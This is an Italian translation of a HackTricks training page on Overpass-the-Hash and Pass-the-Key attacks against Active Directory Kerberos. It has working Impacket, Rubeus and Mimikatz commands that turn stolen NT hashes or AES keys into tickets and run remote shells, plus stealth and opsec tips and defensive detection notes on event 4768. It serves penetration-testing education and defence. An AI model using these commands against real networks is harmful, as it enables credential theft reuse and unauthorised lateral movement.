# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Su Pass the Hash/Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>Oltrepassare l'hash/Passare la chiave (PTK)

L’attacco **Overpass The Hash/Pass The Key (PTK)** è progettato per gli ambienti in cui il protocollo NTLM tradizionale è limitato e l’autenticazione Kerberos ha la precedenza. Questo attacco sfrutta l’hash NTLM o le chiavi AES di un utente per richiedere ticket Kerberos, consentendo l’accesso non autorizzato alle risorse di una rete.

A rigore:

- **Over-Pass-the-Hash** indica di solito la conversione dell’**hash NT** in un TGT Kerberos tramite la chiave Kerberos **RC4-HMAC** .
- **Pass-the-Key** è la variante più generica, in cui si possiede già una chiave Kerberos, ad esempio **AES128/AES256** , e la si usa per richiedere direttamente un TGT.

Questa differenza è importante negli ambienti protetti: se **RC4 è disabilitato** o non è più previsto dal KDC, il solo **hash NT non è sufficiente** e serve una **chiave AES** (oppure la password in chiaro da cui ricavarla).

Per eseguire questo attacco, il primo passaggio consiste nell’acquisire l’hash NTLM o la password dell’account dell’utente preso di mira. Una volta ottenute queste informazioni, è possibile richiedere un Ticket Granting Ticket (TGT) per l’account, che consente all’autore dell’attacco di accedere ai servizi o ai computer per cui l’utente dispone delle autorizzazioni.

La procedura può essere avviata con i seguenti comandi:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Negli scenari che richiedono AES256, è possibile utilizzare l’opzione `-aesKey [AES key]`:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

Anche `getTGT.py` supporta la richiesta diretta di un **ticket di servizio tramite un AS-REQ** con `-service <SPN>`, utile quando si desidera un ticket per uno SPN specifico senza un TGS-REQ aggiuntivo:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Inoltre, il ticket ottenuto può essere utilizzato con vari strumenti, tra cui `smbexec.py` o `wmiexec.py`, ampliando la portata dell’attacco.

Problemi come _PyAsn1Error_ o _KDC cannot find the name_ si risolvono in genere aggiornando la libreria Impacket o usando il nome host invece dell’indirizzo IP, per garantire la compatibilità con il KDC Kerberos.

Una sequenza di comandi alternativa che usa Rubeus.exe mostra un altro aspetto di questa tecnica:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Questo metodo rispecchia l’approccio **Pass the Key** , concentrandosi sull’appropriazione del ticket e sul suo utilizzo diretto a fini di autenticazione. In pratica:

- `Rubeus asktgt` invia direttamente la **richiesta e la risposta Kerberos AS-REQ/AS-REP grezze** e **non** richiede privilegi di amministratore, a meno che non si voglia prendere di mira un’altra sessione di accesso con `/luid` o crearne una separata con `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` inserisce materiale di autenticazione in una sessione di accesso e quindi **interagisce con LSASS**; di solito servono privilegi di amministratore locale o `SYSTEM` e l’attività è più facilmente rilevabile da un EDR.

Esempi con Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Per rispettare le misure di sicurezza operativa e usare AES256, è possibile applicare il seguente comando:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` è pertinente perché il traffico generato da Rubeus differisce leggermente dal traffico Kerberos nativo di Windows. Si noti inoltre che `/opsec` è pensato per il traffico **AES256** ; con RC4, in genere è necessario usare `/force`, vanificando gran parte dello scopo, perché **RC4 nei domini moderni è già di per sé un forte indicatore**.

## <span class="translation-source-anchor" id="detection-notes"></span>Note sul rilevamento

Ogni richiesta di TGT genera l’**evento `4768`** sul controller di dominio. Nelle versioni attuali di Windows, questo evento contiene campi più utili di quanto riportato nelle descrizioni meno recenti:

- `TicketEncryptionType` indica il tipo di crittografia usato per il TGT rilasciato. I valori tipici sono `0x17` per **RC4-HMAC**, `0x11` per **AES128** e `0x12` per **AES256**.<sup>[[3]](#references)</sup>
- Gli eventi aggiornati espongono anche `SessionKeyEncryptionType`, `PreAuthEncryptionType` e i tipi di crittografia pubblicizzati dal client, aiutando a distinguere la **reale dipendenza da RC4** da impostazioni predefinite legacy fuorvianti.
- La presenza di `0x17` in un ambiente moderno è un chiaro indizio che l'account, l'host o il percorso di fallback del KDC consente ancora RC4 e, di conseguenza, agevola maggiormente l'Over-Pass-the-Hash basato sull'hash NT.

Dal novembre 2022, con gli aggiornamenti di hardening Kerberos, Microsoft sta riducendo progressivamente l'uso predefinito di RC4; le indicazioni attualmente pubblicate invitano a **rimuovere RC4 come tipo di crittografia predefinito presunto per i controller di dominio AD entro la fine del secondo trimestre del 2026**. Dal punto di vista offensivo, ciò significa che il **Pass-the-Key con AES** è sempre più la strada affidabile, mentre il classico **OpTH basato solo sull'hash NT** continuerà a fallire più spesso negli ambienti con hardening.<sup>[[3]](#references)</sup>

Per ulteriori dettagli sui tipi di crittografia Kerberos e sul comportamento correlato dei ticket, consulta:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Variante più discreta

> [!WARNING]
> Ogni sessione di accesso può avere un solo TGT attivo alla volta, quindi fai attenzione.

1. Crea una nuova sessione di accesso con **`make_token`** di Cobalt Strike.
2. Quindi usa Rubeus per generare un TGT per la nuova sessione di accesso senza influire su quella esistente.

Puoi ottenere un isolamento simile direttamente con Rubeus usando una sessione sacrificabile di **tipo di accesso 9** :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

In questo modo eviti di sovrascrivere il TGT della sessione corrente ed è in genere più sicuro che importare il ticket nella sessione di accesso esistente.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Tarlogic - Kerberos (II): Come attaccare Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (repository GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Rilevare e correggere l'uso di RC4 in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

